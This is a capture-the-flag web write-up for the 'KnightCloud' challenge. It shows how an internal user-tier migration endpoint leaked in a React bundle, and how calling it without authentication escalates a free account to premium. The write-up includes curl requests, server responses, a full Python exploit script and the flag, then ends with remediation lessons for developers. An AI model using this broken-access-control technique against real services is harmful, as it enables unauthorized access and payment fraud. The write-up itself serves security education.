# KnightCloud Writeup

**Category:** Web
**Author:** TareqAhamed
**Flag:** `KCTF{Pr1v1l3g3_3sc4l4t10n_1s_fun}`

---

## Challenge Description

> Your startup just signed up for KnightCloud's enterprise SaaS platform, but the premium features are locked behind a paywall. As a security researcher, you've been tasked to test their platform's security. Can you find a way to access the premium analytics dashboard without paying?

So basically, we need to bypass the paywall and access premium features without actually paying. Classic.

---

## Initial Recon

First things first, let's see what we're working with. Visiting the site, we get a slick-looking SaaS platform with login, registration, and a pricing page showing Free/Premium/Enterprise tiers.

Looking at the page source, it's a React app (Vite build). The interesting stuff is always in the JavaScript bundles, so let's dig in:

```bash
curl -s http://23.239.26.112:8091/assets/index-DH6mLR_s.js
```

## The Juicy Part - Source Code Analysis

Scrolling through the minified JS, I found something that made me smile:

```javascript
window.__KC_INTERNAL__={
  config: {
    migrationEndpoints: {
      userTier: "/internal/v1/migrate/user-tier",
      userData: "/internal/v1/migrate/user-data",
      billing: "/internal/v2/migrate/billing"
    }
  },
  features: {
    enableLegacyMigration: true,
    // ... other stuff
  },
  examples: {
    upgradeUserExample: {
      endpoint: "/api/internal/v1/migrate/user-tier",
      method: "POST",
      body: {u: "user-uid-here", t: "premium"},
      validTiers: ["free", "premium", "enterprise"]
    }
  }
}
```

Wait, what? They literally left an **internal API endpoint** exposed in the frontend code, complete with an example of how to use it! This is like leaving your house keys under the doormat and putting a sign that says "keys are under the doormat."

The endpoint `/api/internal/v1/migrate/user-tier` takes two parameters:
- `u` - user ID
- `t` - tier (free, premium, or enterprise)

## The Attack Plan

1. Register a new account to get a user ID
2. Call the internal endpoint to upgrade ourselves to premium
3. Access the premium analytics dashboard
4. Profit (get the flag)

## Exploitation

### Step 1: Register an Account

```bash
curl -X POST "http://23.239.26.112:8091/api/auth/register" \
  -H "Content-Type: application/json" \
  -d '{"email":"hacker@evil.com","password":"Password123456","fullName":"Hacker Man"}'
```

Response:
```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...",
  "user": {
    "uid": "d5cbd937-64d0-4c11-89e0-82e1e31ec3ea",
    "email": "hacker@evil.com",
    "subscriptionTier": "free"
  }
}
```

Got our user ID: `d5cbd937-64d0-4c11-89e0-82e1e31ec3ea`

### Step 2: Privilege Escalation via Internal Endpoint

Now for the fun part - let's upgrade ourselves to premium without paying a dime:

```bash
curl -X POST "http://23.239.26.112:8091/api/internal/v1/migrate/user-tier" \
  -H "Content-Type: application/json" \
  -d '{"u":"d5cbd937-64d0-4c11-89e0-82e1e31ec3ea","t":"premium"}'
```

Response:
```json
{
  "success": true,
  "uid": "d5cbd937-64d0-4c11-89e0-82e1e31ec3ea",
  "tier": "premium"
}
```

No authentication required. No authorization check. Just vibes.

### Step 3: Get the Flag

Now that we're premium, let's hit up that analytics endpoint:

```bash
curl "http://23.239.26.112:8091/api/premium/analytics" \
  -H "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
```

Response:
```json
{
  "success": true,
  "analytics": {
    "totalRequests": 15847,
    "activeUsers": 342,
    "conversionRate": 4.7,
    "revenue": 28450,
    "growth": 23.5,
    "flag": "KCTF{Pr1v1l3g3_3sc4l4t10n_1s_fun}"
  }
}
```

## Full Exploit Script

```python
#!/usr/bin/env python3
import requests
import random
import string

BASE_URL = "http://23.239.26.112:8091"

# Generate random email
rand = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
email = f"hacker_{rand}@evil.com"

# Step 1: Register
print(f"[*] Registering: {email}")
resp = requests.post(f"{BASE_URL}/api/auth/register", json={
    "email": email,
    "password": "Password123456",
    "fullName": "Hacker"
})
data = resp.json()
token = data['token']
user_id = data['user']['uid']
print(f"[+] User ID: {user_id}")

# Step 2: Upgrade to premium via internal endpoint
print(f"[*] Upgrading to premium...")
resp = requests.post(f"{BASE_URL}/api/internal/v1/migrate/user-tier", json={
    "u": user_id,
    "t": "premium"
})
print(f"[+] Upgrade: {resp.json()}")

# Step 3: Get flag from premium analytics
print(f"[*] Fetching analytics...")
resp = requests.get(f"{BASE_URL}/api/premium/analytics",
    headers={"Authorization": f"Bearer {token}"})
data = resp.json()
print(f"\n[FLAG] {data['analytics']['flag']}")
```

## What Went Wrong (For the Developers)

This challenge demonstrates several critical security failures:

1. **Exposed Internal APIs**: The frontend JavaScript contained references to internal/administrative endpoints that should never be visible to users.

2. **No Authentication on Sensitive Endpoints**: The `/api/internal/v1/migrate/user-tier` endpoint had zero authentication. Anyone could call it.

3. **No Authorization Checks**: Even if auth was required, there should be checks to ensure only admins can modify user tiers.

4. **Information Disclosure**: The `window.__KC_INTERNAL__` object literally provided a tutorial on how to exploit the app.

## Lessons Learned

- **Never expose internal APIs in client-side code** - If it's internal, keep it internal
- **Always authenticate sensitive endpoints** - No exceptions
- **Implement proper authorization** - Just because someone is logged in doesn't mean they should access everything
- **Remove debug/migration code before production** - That `enableLegacyMigration: true` flag was a red flag
- **Security through obscurity is not security** - Minifying JS doesn't hide your secrets

---

**Flag:** `KCTF{Pr1v1l3g3_3sc4l4t10n_1s_fun}`

*Privilege escalation IS fun, indeed.*
